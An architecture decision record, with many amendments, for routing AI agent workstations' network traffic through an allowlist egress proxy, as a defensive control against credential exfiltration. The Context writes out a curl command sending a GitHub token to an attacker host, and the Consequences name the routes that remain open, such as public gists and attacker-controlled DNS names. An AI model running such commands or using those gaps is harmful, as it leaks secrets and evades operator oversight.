# ADR-0028: Workstation egress runs through an allowlist proxy

Date: 2026-09-20 · Status: accepted · Amends: ADR-0017 (decision 9, "open egress") · Amended 2026-09-20 (decision 3: the hub entry is the MCP listener, #238); 2026-10-01 (consequences: a docker loop behind a loopback listener is refused, #474); 2026-10-01 (decision 3: the loop listener does not refuse a host.docker.internal Host, #508); 2026-10-05 (decision 4: a loop's own entries, keyed by its proxy token, #599); 2026-10-06 (decision 4: the operator's extra hosts are stored and change while the hub runs, #542); 2026-10-06 (decision 4: brokered MCP servers open no host, #622); 2026-10-07 (decision 4: a loop's own entries are removed, #626); 2026-10-08 (decision 5: the wall is ensured at every docker wake, #657); 2026-10-11 (decision 5: a rebuilt proxy image replaces the proxy, #715); 2026-10-16 (decision 1: each workstation has a network of its own, and no NET_RAW, #906); 2026-10-20 (decision 4: `*.example.com` is the domain form, #972); 2026-10-20 (decision 4: a domain form names a domain, not a top-level one, #981); 2026-11-29 (decision 4: a loop is known by the proxy's address on its network, for its team's hosts, #1737); 2026-12-24 (decision 4: the routes take a host with a port of its own, #2022); 2026-12-25 (decision 4: a loop asks for a host and an admin decides, #2043); 2026-12-25 (decision 4: the request's link is built from --public-url, #2049); 2026-12-25 (decision 4: a loop can't ask for the control room's own name, #2058); 2026-12-25 (decision 4: a decision wakes the asking loops, #2046); 2026-12-29 (decision 4: a request holds several hosts, #2072); 2026-12-29 (decision 4: a loop changes its waiting request, #2073); 2026-12-31 (decisions 1 and 3: a loop network is isolated from the host, #2093)

## Context

ADR-0017 gave every workstation full outbound network and recorded the
consequence honestly: injected secrets are readable by the loop, so a loop
steered by untrusted content it reads can `curl -d "$GH_TOKEN" https://attacker`
and the value leaves. Containment stops code from escaping the wall, not the
agent from handing out a credential it legitimately holds.

The structural fix is the credential broker (#30, L4): the agent wields a
capability and never sees the value. The operator decided on 2026-09-19 that L1
closes without it — with output redaction (#150, shipped) and this: cutting the
path from the workstation to arbitrary hosts, at the network layer rather than
by asking the agent nicely (#193).

## Decision

1. **Workstations live on an internal network and reach the world only through
   a proxy.** A single docker network `spool-egress` created `--internal` — the
   daemon installs no route off it — carries every docker workstation. One
   shared proxy container, `spool-egress-proxy`, sits on both that network and
   the default bridge and is the only thing that can forward outward. Both are
   named after the proxy image, so a hub configured with a different one (the
   tier-2 suite's, say) builds its own wall instead of joining a running
   fleet's.
   `--internal` is the enforcement: it is the daemon's own rule, not a
   convention a loop can opt out of, and a process inside the workstation
   cannot reach an address the network has no route to no matter what it runs.

   **Amendment (2026-10-16, #906): each workstation has a network of its
   own, and no NET_RAW.** A loop's hub MCP calls cross its network to the
   proxy as plain HTTP, carrying its bearer token. So no other workstation
   shares that network, and no workstation can forge packets on any.
   - **A loop network per workstation.** Each docker loop's workstation
     sits on `<wall>-loop-<loop id>`, an `--internal` network with the
     proxy and nothing else. The proxy joins it before the workstation is
     provisioned, and a proxy provisioned anew rejoins every loop network
     of its wall. The proxy's name resolves on each, so `HTTP_PROXY` is
     unchanged. Workstations can no longer reach each other at all. A
     network already there under a loop network's name, or the wall's, is
     refused unless it is internal.
   - **`--cap-drop NET_RAW` on every container the hub runs from the
     workstation image:** each workstation, login check and model
     resolution. Even on a network it shares, none can forge a packet.
     ping, traceroute and packet capture no longer work inside one;
     nothing that makes ordinary connections needs it. The #599
     amendment's note that workstations keep docker's default `NET_RAW`
     no longer holds.
   - **The wall's own network stays,** and is not removed once its
     workstations have moved off. The proxy is created on it, and the
     throwaway login check runs on it. A login check holds no hub token,
     and its one call, to Anthropic's API, is TLS end to end through the
     proxy.
   - **Old workstations move at their next wake.** A workstation's label
     records its posture (the dropped capability and its network), and
     one under another posture is replaced, its volume kept, as a rebuilt
     image's is (#715). This replaces the recreate control as the
     migration path the consequences name for the network.
   - **A loop network goes with its loop.** Destroy detaches the proxy and
     removes the network. The wall's network and the proxy still outlive
     every loop, as decision 5 says.
   - **About 30 docker loops per daemon by default.** Each loop network
     takes an address pool, and docker's default pools hold about 30
     networks. Past that, provisioning fails with a message naming
     `default-address-pools` in the daemon's `daemon.json`, which the
     operator widens.

   The operator approved both changes on 2026-10-16, after confirming that
   neither touches the proxy's job or the cloud runtime.

2. **The proxy is ours, in Go, stdlib-only.** `cmd/rulo-egress` is an ordinary
   forward proxy: `CONNECT host:port` for TLS, absolute-form requests for plain
   HTTP. It matches the requested host name *and port* against the allowlist
   *before* dialing and refuses everything else with `403` and a body naming the host,
   so a blocked call fails fast and legibly inside the turn instead of hanging.
   Squid or tinyproxy would do the same job; a ~200-line stdlib proxy avoids a
   new dependency, a config dialect, and an image we do not control, and it
   lets the allowlist be a Go value the tier-2 suite can drive directly.
   The image is `FROM scratch` plus the static binary.

3. **The hub is reached through the proxy too, and only its loop-facing
   listener is.** An internal network has no
   route to the host gateway either, so `host.docker.internal` moves from the
   workstation to the proxy container (`--add-host …:host-gateway`) and a
   loop's MCP traffic is proxied like anything else. The gateway is the one
   entry that is *not* compiled in: it is the operator's own machine, so the
   runtime allowlists it on one port alone — `--mcp-listen`, which serves the
   MCP endpoint and nothing else. The operator's API and control room are on
   `--listen`, which is on no allowlist and therefore not a destination a
   workstation has at all. Allowlisting the API port instead would have handed
   every loop the unauthenticated admin API (#238): its own conversations,
   every other owner's, the fleet's settings, and the creation of a *bare*
   loop that runs outside any container. That separation is at the network
   layer on purpose — it holds whether or not the API's own authentication is
   right, and it held before the API had any. A proxy whose configuration
   has changed — a moved hub, a new image — is replaced rather than kept,
   since run arguments are fixed at creation. `HTTP_PROXY`, `HTTPS_PROXY` and their lowercase twins are set in every
   exec env, with `NO_PROXY=localhost,127.0.0.1` so a loop's own local servers
   stay direct. `claude`, `gh`, `git`, `go`, `npm` and Go's own HTTP client all
   honour them — which is what makes a *forward* proxy the cheap shape here.

   **Amended by ADR-0030:** the operator listener now carries a credential of
   its own. This decision remains the reason a workstation cannot reach it at
   all; that one covers the callers the network cannot tell apart.

   **Amendment (2026-10-01, #508):** the loop listener turns off the MCP
   SDK's DNS-rebinding guard. The guard refuses a request that arrives on a
   loopback address naming another host. Docker Desktop delivers every
   workstation's request that way, on the host's loopback while naming
   `host.docker.internal`, so on Docker Desktop no docker loop reached the
   hub. The guard protects an endpoint that takes no credential. On this
   listener every request has shown a loop's bearer token before the SDK
   sees it, and a page that rebinds a name to 127.0.0.1 cannot know one, so
   the token is what keeps such a page out. The operator approved the change
   on 2026-10-01.

   **Amendment (2026-12-31, #2093): a loop network is isolated from the
   host.** Decision 1 and this one took `--internal` to leave no route to
   the operator's machine. It leaves one: Docker gives the host an address
   on every internal bridge network, so a workstation could connect to
   anything the host serves on all its addresses, and the proxy never saw
   it. Measured on Docker 29.4.2.
   - **The host has no address on a new loop network.** The hub makes each
     with the bridge driver's `isolated` gateway mode, for IPv4 and IPv6,
     and the wall's own network, where login checks and sign-ins run, the
     same way. The proxy still reaches the hub over the default bridge, as
     before.
   - **Existing networks are made again** at the hub's start, their loops
     awake or not, since a network's options are fixed when it is made. If
     Docker isn't up yet, that waits for the first docker loop's wake. A
     hub with no docker loop leaves them alone, since they may be another
     hub's on the same Docker (decision 4, #542). Each
     container is taken off the old network and put on the new one, so a
     workstation keeps its processes and what is installed in it;
     connections open at that moment are cut.
   - **It is tried once a hub run,** before any docker loop's turn, since a
     later try could cut a loop off in the middle of one. When it fails, the
     containers go back on the network as it was, the hub warns, and its
     next start tries again.
   - **It needs Docker Engine 28.** On an older one, or one whose version
     the hub can't read, it makes the networks as before and warns. It
     doesn't refuse to run: the operator can upgrade, or have the services
     listen on 127.0.0.1. After an engine upgrade the hub has to be
     restarted.
   - **Networks from before the rename stay as they are** (ADR-0074). A
     workstation still on one can reach the host until its loop's next wake
     makes it again behind this wall. The hub doesn't cut it off sooner,
     because the hub that a failed upgrade rolls back to needs that network
     and puts no workstation back on one.

   The operator approved closing this on 2026-12-31.

4. **The allowlist is a default fleet-wide list, extendable per loop later.**
   The default is what a loop needs to do its job: Anthropic's API and Claude
   Code's install/update hosts, GitHub (api/web/objects/codeload), the Go module
   proxy and checksum database, the npm registry, Debian's archives for the
   image's own package manager, and the hub. It is a Go value in
   `internal/egress`, linked into the proxy binary, so adding a host is a PR
   with a reason rather than a config file nobody reviews; `--egress-allow`
   extends it for one fleet without a rebuild. An entry is a host, optionally
   with one port; without a port it permits 80 and 443 only, so an allowlisted
   host is a web destination and not a tunnel to every port it happens to
   listen on. Per-loop extension —
   a loop that must read the web is granted it explicitly — is the same
   decision keyed on the requesting workstation's address, and lands separately
   (#193 follow-up); nothing here needs to change shape for it.

   **Amendment (2026-10-05, #599): a loop's own entries are keyed by a proxy
   token, not its address.** A loop's attached http MCP servers (ADR-0043)
   are the first per-loop entries: each server's host, with its port when
   that isn't 80 or 443. Loopback servers are inside the wall already, and a
   stdio server's hosts can't be read from its config.
   - **Keyed on a token, not the address.** The token is the loop's hub
     MCP token (ADR-0026). A wake of a loop with entries of its own carries
     it in its proxy URL (`http://<loop>:<token>@…`). That URL crosses
     value-less like the loop's other variables, and the proxy matches the
     `Proxy-Authorization` the token arrives in. The address keying planned
     above would have been weaker twice over. Workstations keep docker's
     default `NET_RAW`, so one can spoof a neighbour's address on the
     shared network. And a restarted workstation can be handed another
     loop's address, with that loop's hosts, until the map is rewritten.
   - **The token exposes nothing new.** The loop already holds it in its
     mcp-config, and the redactor already knows it, so an echoed proxy URL
     shows a placeholder. The proxy already carries it in the loop's hub
     traffic. Anyone who has it can already act as the loop at the hub,
     which is more than reaching the loop's hosts.
   - **A request without the token gets the fleet's list,** as every request
     did before, so a client that ignores proxy credentials loses only its
     loop's extra hosts. The proxy never relays the token upstream.
   - **The proxy is not recreated to change them.** The hub keeps every
     loop's entries for its run, filed under the token's SHA-256, and copies
     the whole file into the proxy (`docker cp`; the image has no shell)
     whenever one loop's entries change. The proxy re-reads the file when its
     bytes change, so no other loop's open tunnel is cut. It doesn't rely on
     the file's timestamp, because `docker cp` keeps only whole seconds. It
     keeps the last good read if a copy lands half-written. A recreated
     proxy gets the file back from the hub. A hub that restarts rewrites the
     file at its first wake: a token outlives the run, so an entry the hub
     no longer knows of must not. A copy that fails leaves the hub's
     record as the proxy last read it, so the next wake retries it rather
     than finding it made, and a detached host can't stay open.
   - **A change lands at the loop's next wake,** as its mcp-config does.

   The operator approved keying on the token on 2026-10-05.

   **Amendment (2026-10-06, #542): the operator's extra hosts are stored
   and change while the hub runs.** The allowlist is the built-in list plus
   a list the operator holds, edited on the Settings page. The proxy still
   matches names before resolution, and per-loop reach is still a
   connection's (#505).
   - **Stored, seeded once by the flag.** The hub stores the list.
     `--egress-allow` seeds it on the first start, and from then on the
     stored list wins. Before this, the flag was the whole list, so an
     operator narrowing it expects that to cut a host. A hub started with
     a flag that differs from the stored list therefore warns at the
     terminal, naming the list in force, and the page shows the flag
     beside it.
   - **The page names hosts; ports stay at the terminal.** An entry added
     there takes 80 and 443. One with a port of its own still comes from
     `--egress-allow`, and the page can remove it.
   - **The list goes in the proxy's file, beside each loop's entries.** It
     is copied in the same way and re-read the same way, so changing it
     recreates nothing and cuts no tunnel. The proxy's start arguments now
     carry the hub's gateway entry alone. Requests with and without a
     token both get the list.
   - **Only a hub's own docker wakes open the file to it.** A hub copies
     the list in only once a wake of its own has written the file this
     run. Until then, the list waits for that wake. A hub that runs no
     docker loop therefore never writes into a proxy that another hub on
     the daemon may share.
   - **The built-in reasons are data.** Each built-in group carries the
     sentence that explains it, which the page shows. Adding a host is
     still a PR with a reason.
   - **An older proxy is replaced.** The proxy's spec names the file
     format, so a proxy from an image without the fleet field is recreated
     once rather than kept refusing the list.

   The operator approved the control room widening the wall while the hub
   runs, with the stored list winning over the flag, on 2026-10-06.

   **Amendment (2026-10-06, #622): brokered MCP servers open no host.** The
   hub now brokers every http MCP server a workstation's hub can reach
   (ADR-0045), so the workstation never dials the server, and the server's
   host is no longer one of the loop's own entries. That leaves the #599
   entries with nothing to carry: a wake opens none, and the proxy matches
   none. The mechanism stays in place until #626 removes it or names a new
   source for it.

   **Amendment (2026-10-07, #626): a loop's own entries are removed.** No
   source for them was named, so the #599 mechanism is gone end to end.
   - **Every loop gets the same list:** the built-in hosts, the hub's
     gateway entry and the operator's extra hosts. A wake's proxy URL
     carries no token again, and crosses in argv as it did before #599.
   - **The proxy's file holds the operator's extra hosts alone,** read
     through `--fleet-file`. It is copied and re-read as #542 describes.
     The file format in the proxy's spec changes with it, so a proxy
     started with the old flag is recreated once.
   - **The proxy still drops any `Proxy-Authorization`** it is sent rather
     than relaying it, as it does every hop-by-hop header.
   - **A per-loop host comes back with a producer.** If a loop needs a
     host the fleet shouldn't have, such as one a stdio server calls, the
     issue that wants it reopens this decision with the source named.

   **Amendment (2026-10-20, #972): `*.example.com` is another spelling of
   the domain form.** An entry on its way in, from the Settings page or
   `--egress-allow`, whose host starts with `*.` is read as the leading
   dot. So `*.example.com` allows what `.example.com` does: the domain and
   everything under it. Only the dotted form is stored, shown and matched,
   so no new `*` is kept or sent anywhere. A `*` anywhere else in a host is
   still refused.
   - **An entry already stored with a `*` stays inert.** One stored before
     the hub refused a `*` still permits nothing at the wall and is still
     left off cloud environments. Reading it as the domain form now would
     open a domain on upgrade that the operator never saw opened.
   - **It is removed as written,** so removing it can't take the dotted
     rule it would read as.

   **Amendment (2026-10-20, #981): a domain form names a domain, not a
   top-level one.** A domain form of one label, `.com` or `*.com` read as
   it, is refused with a message naming the fix, since it opens every name
   under that top-level domain at the wall and in every cloud environment.
   Two labels is the floor: `.co.uk` still passes, because telling a public
   suffix apart needs a list the hub doesn't carry. One already stored
   permits nothing at the wall and is left off cloud environments, as a
   stored `*` is: a narrowing, so the operator checks Settings → Egress for
   one.

   **Amendment (2026-11-29, #1737): a loop is known by the proxy's
   address on its network, for its team's hosts.** #626 asked for the
   per-loop source to be named before per-loop reach came back. A team's
   extra egress hosts (ADR-0066) are that source. The operator chose
   this keying on 2026-11-29, in a direct message to Terra recorded on
   #1737, after Elliot's security read.
   - **Keyed on the network, not a token.** Since #906 each workstation
     sits alone with the proxy on its own loop network, so the proxy's
     address that a request reaches names the loop. The sender must also
     be on that address's subnet: the relay's check (ADR-0064), which
     the allowlist shares. The loop sends nothing new, and its proxy URL
     still carries no token.
   - **The proxy's file names every docker loop,** in a team or not, at
     the proxy's address on its network, with its team's extra hosts.
   - **Only a loop the file names reaches the operator's extra hosts,**
     and its team's on top. A request the file names no loop for gets
     the built-in list and the gateway entry alone. This narrows #542's
     "Requests with and without a token both get the list" and #626's
     "every loop gets the same list", which stand as the record of what
     held until now. The throwaway login check, on the wall's network,
     needs only Anthropic, which is built in.
   - **A wake writes the file before the workstation runs.** Once the
     loop's network is up, the hub rewrites the file whenever an address
     or a list moved since the last write, and a write that fails, or a
     file that doesn't name the loop, fails the wake. So a workstation
     never runs under the entry another loop's network left at a reused
     address.
   - **A removed loop network leaves the file.** Destroy rewrites the
     file once the proxy has left the network.
   - **A change of a team's hosts, or of a loop's team, rewrites the file
     at once.** The proxy re-reads it as #542 describes, so no tunnel is
     cut. A copy that fails is retried at the next wake, and until it
     lands the egress view's `teams_applied_at` is absent, so a narrowing
     that hasn't held is seen.
   - **An older proxy is replaced.** The file format in the proxy's spec
     changes, so a proxy that would give every request the fleet's hosts,
     and no loop its team's, is recreated once.

   **Amendment (2026-12-24, #2022): the egress routes take a host with a
   port of its own.** This reverses #542's "The page names hosts; ports
   stay at the terminal". The flag only seeds the list on a hub's first
   start, so a hub past it had no way to open a port at all. The operator
   approved the change on 2026-12-24, recorded on #2022.
   - **An entry opens the one port it names,** from 1 to 65535, on the
     hub's list or a team's. One without a port still opens 80 and 443.
     An admin edits the lists, as before.
   - **The routes refuse the hub's own machine.** An entry that would
     open `host.docker.internal`, by that name or by a domain holding it,
     is refused whichever port it names, and with none. Until now the
     routes took it without a port, which opened 80 and 443 there, where
     the operator's TLS proxy may serve the control room (#238). An entry
     stored before stays in force until an admin removes it, and
     `--egress-allow` still seeds one, typed at the machine's own
     terminal.
   - **What a port hands a loop:** a raw tunnel to that service through
     `CONNECT`, which the proxy can't see into. The match is still by
     name, before resolution, so an entry for another name that resolves
     to the operator's machine opens that port there.

   **Amendment (2026-12-25, #2043): a loop may ask for a host, and an admin
   decides.** Until now a loop could only say in chat what it was refused,
   and an admin typed the host. The operator chose on 2026-12-25 that a loop
   asks the hub and an admin allows or rejects the request in the control
   room, recorded on #2041. That only admins decide, that an allowed host
   stays, the cap of five and that a rejection stands are his answers there.
   - **An ask changes no list.** Only a docker loop on a hub whose wall is
     on may ask, on the loop listener, and the hub takes the loop from its
     token. The request holds one host, with a port or without, and each
     asking loop's reason. A teammate asking for the same host and port
     joins it.
   - **What may be asked for is narrower than what an admin may add:** one
     exact host, never a domain form, in the ASCII characters of a host
     name, since a letter of another alphabet can draw the same as a Latin
     one. What the routes refuse is refused here too, and so are Langfuse's
     hosts, which the proxy refuses whatever the lists say. A host the lists
     already open to the loop, judged by host and port as the proxy judges
     it, makes no request.
   - **Only an admin reads or decides requests.** An allow names the list,
     the loops' team's or the hub's, and stores the host on it in the same
     write as the decision. A request is decided once: a second decision is
     refused with the outcome. The host an admin saw is the one allowed,
     since a request's host never changes. A host allowed another way closes
     the pending requests it answers.
   - **An allowed host stays until an admin removes it.** The list says
     which request it came from. No host ends by itself.
   - **A loop has at most five requests pending.** A rejected host and port
     stays rejected for the loop that asked, until an admin reopens the
     request or allows it after all. It is judged by port, not by spelling:
     an ask that would open any port the loop was rejected for on that host
     is answered by the rejection.
   - **A loop that is deleted or changes team takes its asks back,** since a
     request is for the team's list. A rejection stops answering for it too:
     nobody could reopen the request for a loop that has left it.

   **Amendment (2026-12-25, #2049): the request's link is built from a start
   flag.** The loop sends its owner a link to the request, and the hub can't
   tell which address people open the control room at. The operator chose on
   2026-12-25 (#2041) that it is given where the hub is started and is no
   setting in the control room: `--public-url`. Without it the loop points
   its owner at Settings → Egress. The link carries no authority: it opens
   the request for a signed-in admin alone.

   **Amendment (2026-12-25, #2058): a loop can't ask for the control room's
   own name.** A host named with `--trusted-host` or `--public-url` is
   refused on any port, as `host.docker.internal` is: allowed by mistake, it
   would open the control room's sign-in page to docker loops. The operator
   approved this on 2026-12-25. An admin may still add such a name by hand.

   **Amendment (2026-12-25, #2046): a decision wakes the loops that asked.**
   A loop that asked is usually blocked on the answer, and its next wake can
   be hours off. The operator chose on 2026-12-25 (#2041) that an allow and a
   reject both wake it.
   - **One wake for decisions made close together.** The loop wakes 10
     seconds after the first one it has not been told of, and the turn tells
     every one made by then. A paused or capped loop is not woken: the wake
     waits for it, as a message does. A hub that restarts before the turn
     wakes the loop again.
   - **What it is told** is one line per request in a note ahead of the turn,
     as a reaction is (ADR-0040): the host, who decided, and a rejection's
     note. It is marked told when that turn completes. A request the loop
     withdrew by changing team is told too, and wakes nobody.
   - **"Open" is said only of a host the proxy has.** It is judged as the
     turn starts, after the wake that may have handed the list over. If the
     proxy hasn't taken it, or an admin has removed the host since, the line
     says that instead.

   **Amendment (2026-12-29, #2072): a request holds up to 10 hosts, and is
   decided as a whole.** The #2043 amendment gave a request one host, so a
   loop that needed three sent its owner three links. The operator chose on
   2026-12-29 that one request holds several, with one reason, and that an
   admin allows or rejects all of it at once rather than host by host.
   - **One decision, one write.** An allow puts every waiting host on the
     list the admin names, and a reject rejects them all. A reopen, and an
     allow of a rejected request, take the whole request too.
   - **A host is still what is remembered.** It never changes, a rejection
     stands per host and port, and the list says which request it came from.
     A host allowed another way is allowed in the request at once, and the
     rest keeps waiting.
   - **A decision names the version of the request the admin read.** The hub
     refuses one made on another version, and stores nothing of it, so no
     host is allowed that the admin wasn't shown. One that names no version
     decides only a request of one host.
   - **The hub answers an ask for each host.** One already open to the loop,
     or rejected for it before, is left out. One the loop's team has pending
     is joined where it is, so no admin sees it twice for one team. If the
     hub refuses any host, nothing is asked, and the loop is told each
     refused host and why, so its corrected ask makes one request.
   - **The limit of five counts requests,** those joined among them, so a
     loop may have up to 50 hosts waiting. An ask that would pass it writes
     nothing.
   - **The loop is told one line per host,** in the one wake.

   **Amendment (2026-12-29, #2073): a loop may change its request while it
   waits.** A loop that named a wrong host could only make a second request
   and leave the first for an admin to reject. The operator chose on
   2026-12-29 that a loop may change the hosts, the ports and the reason, or
   take the request back, and that a decided request, allowed or rejected,
   doesn't change.
   - **The new list and reason replace the loop's old ones,** under the same
     link. A new host passes the checks of a new ask, and if the hub refuses
     one, nothing changes. A host itself is still never edited: a correction
     takes one back and adds another. An empty list takes it all back, and
     the request no longer counts against the five.
   - **Each loop changes its own part.** A host one loop takes back stays for
     a teammate that asks for it. A loop that joined changes its reason or
     takes its ask back, and only the loop that made the request adds hosts.
     At most 10 hosts wait in a request, a teammate's among them.
   - **Each change is a new version of the request.** That a decision naming
     no version decides a request of one host now holds only while the
     request has never changed, since its one host may not be the one the
     admin read.
   - **What the request said before is not kept,** and the loop is told
     nothing later of a host it took back itself.

5. **Lifecycle matches the workstation's.** The network and the proxy are
   ensured idempotently before a workstation is provisioned, and the proxy runs
   `--restart unless-stopped`, so both survive daemon and orchestrator
   restarts. Neither is torn down with a loop: they are fleet infrastructure,
   and `docker network rm` on a network with members would fail anyway.

   **Amendment (2026-10-08, #657): the wall is ensured at every docker wake.**
   Not only before a provision: a wake of a workstation that already exists
   ensures the network and the proxy too, and catches the proxy's file up
   with the operator's extra hosts. A hub run whose workstations all
   survived from the last run provisions nothing, so until this it never
   wrote the file, and a host added on Settings never reached the proxy.
   The cost is a few docker CLI queries per wake.

   **Amendment (2026-10-11, #715): a rebuilt proxy image replaces the
   proxy.** The proxy's spec now carries the ID of its image as well as its
   name, so a `make image` that rebuilds the proxy under the same tag
   replaces it at the next docker wake, as any changed spec does. Every
   hub's proxy is therefore replaced once, at the first docker wake after
   this lands. With its image gone, a running proxy is kept rather than
   removed with nothing to replace it from.

6. **The bare runtime is explicitly outside this.** A bare loop is a host
   process with the host's network; there is no wall to put a door in. The docs
   already badge it *uncontained* and this is one more thing that badge means.

## Consequences

- The L1 exit criterion grows a clause: a workstation cannot exfiltrate what it
  holds to arbitrary hosts. A stolen token still has to leave through a host on
  the allowlist — GitHub is on it, so a loop *can* still write a secret into a
  public gist. Redaction (#150) and least-privilege scoping remain load-bearing;
  the broker (#30) is still the structural fix.
- **Matching is on the requested name, not the resolved address.** A name the
  agent controls that resolves wherever it likes is not stopped by this; DNS and
  TLS-inspecting filtering were out of scope by decision. The allowlist is a
  list of hosts we trust *as destinations*, which is exactly as strong as the
  weakest of them.
- Existing workstations keep their old network until they are recreated: the
  network is fixed at `docker run`. The control room's recreate control
  (ADR-0021) is the migration path, and a workstation still on the bridge is
  simply in the pre-#193 posture.
- A loop that needs a host nobody anticipated now fails instead of silently
  succeeding, and the operator has to add it. That cost is the point, but it
  means the default list is a thing we maintain — measured, not guessed, and
  changed by PR.
- **Only what honours proxy variables gets out.** `git` over SSH does not: a
  loop must clone and push over HTTPS with its gh credential, which is what the
  workstation image and ADR-0017's "loops clone themselves" already assume, and
  anything raw-socket is cut with it. What a proxy *can* carry is `CONNECT` to
  any port, which is why the allowlist names ports: an entry without one
  permits 80 and 443, and the gateway permits the hub's port and nothing else.
  A loop therefore has no tunnel to ssh or a database on the operator's own
  machine — the reach a workstation on the bridge did have.
- **Name resolution is not a way out either.** Docker's embedded resolver on an
  `--internal` network answers for containers on that network and nothing else:
  measured on the fleet's daemon, a container there resolves the proxy by name
  and `getent hosts example.com` fails, while the same image on the bridge
  resolves it. So the low-bandwidth channel of encoding data in DNS labels is
  closed by the same wall, not left open beside it.
- One more long-lived container per fleet (not per loop): a scratch-image Go
  process, idle between requests, well inside the QUALITY.md envelope.
- **The operator now binds two ports.** With docker workstations `--mcp-listen`
  must name an address the bridge can reach, which was previously true of the
  single listener and so exposed the API with it; now the address the bridge
  can reach carries one endpoint whose only caller is a loop holding that
  loop's own bearer token. The hub refuses to start if the two listeners would
  be the same socket, since that silently restores the old hole, and it warns
  at boot when the default runtime is docker and `--mcp-listen` is on loopback
  — a fleet whose one allowed destination is the one it cannot route to comes
  up looking healthy and never wakes.

  **Amendment (2026-10-01, #474):** the boot warning reached only a hub whose
  *default* runtime was docker, so a docker loop on a bare-default hub came
  up mute with nothing said. Creating a docker loop is now refused (`400
  loop_listener_unreachable`, naming `--mcp-listen <bridge gateway>:<port>`)
  when the bridge gateway is an address of this machine, which is how a
  workstation reaches the hub on an engine that runs here, and `--mcp-listen`
  is bound to neither a wildcard nor that gateway: loopback, or any other one
  address, refuses the connection. The boot warning applies the same test. An engine in a VM, such
  as Docker Desktop's, has no bridge gateway on this machine and forwards
  `host.docker.internal` to its loopback itself, so neither the warning nor
  the refusal fires there, nor when the engine cannot report its bridge.
- Proxy denials are logged by host, never by URL: a query string can carry a
  credential, and this log is the one place a blocked exfiltration attempt is
  visible at all.
